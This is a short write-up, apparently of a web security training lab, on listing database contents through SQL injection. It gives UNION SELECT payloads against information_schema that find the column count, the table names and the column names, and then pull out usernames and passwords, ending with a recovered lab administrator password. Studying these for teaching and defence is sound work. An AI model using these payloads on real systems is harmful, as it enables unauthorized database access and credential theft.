## Listing the contents of the database
`information_schema.tables` provides a list of tables in the database

```sql
    ' UNION SELECT * FROM information_schema.tables
```

This will indicate the numbers and names of tables.

From there, we can explore further and get more details of each table

```sql
    ' UNION SELECT * FROM information_schema.tables WHERE table_name = 'name_table'
```

## Laboratory

**Objective:** List database contents on non-Oracle databases

**Procedure:**

1. Select one of the categories, intercept the query, and send it to Repeater

2. Identify the number of columns
### Payload Used
```sql
' UNION SELECT 'a','a' --
```
This returns status code 200 (success)

3. Now identify the column names and which table stores the users

### Payload Used
```sql
' UNION SELECT table_name, null FROM information_schema.tables
```

Table name found: `users_cuqqbk`

4. Inside `users_cuqqbk`, search for the column names

### Payload Used
```sql
' UNION SELECT column_name,null FROM information_schema.columns WHERE table_name = 'users_cuqqbk'
```

Column names found: `password_bqbvsu`, `username_njqicf`

5. Now retrieve the data from `users_cuqqbk`

### Payload Used
```sql
' UNION SELECT username_njqicf,password_bqbvsu FROM users_cuqqbk --
```

Administrator's password found: `nj46k4a8ca923691jn8w`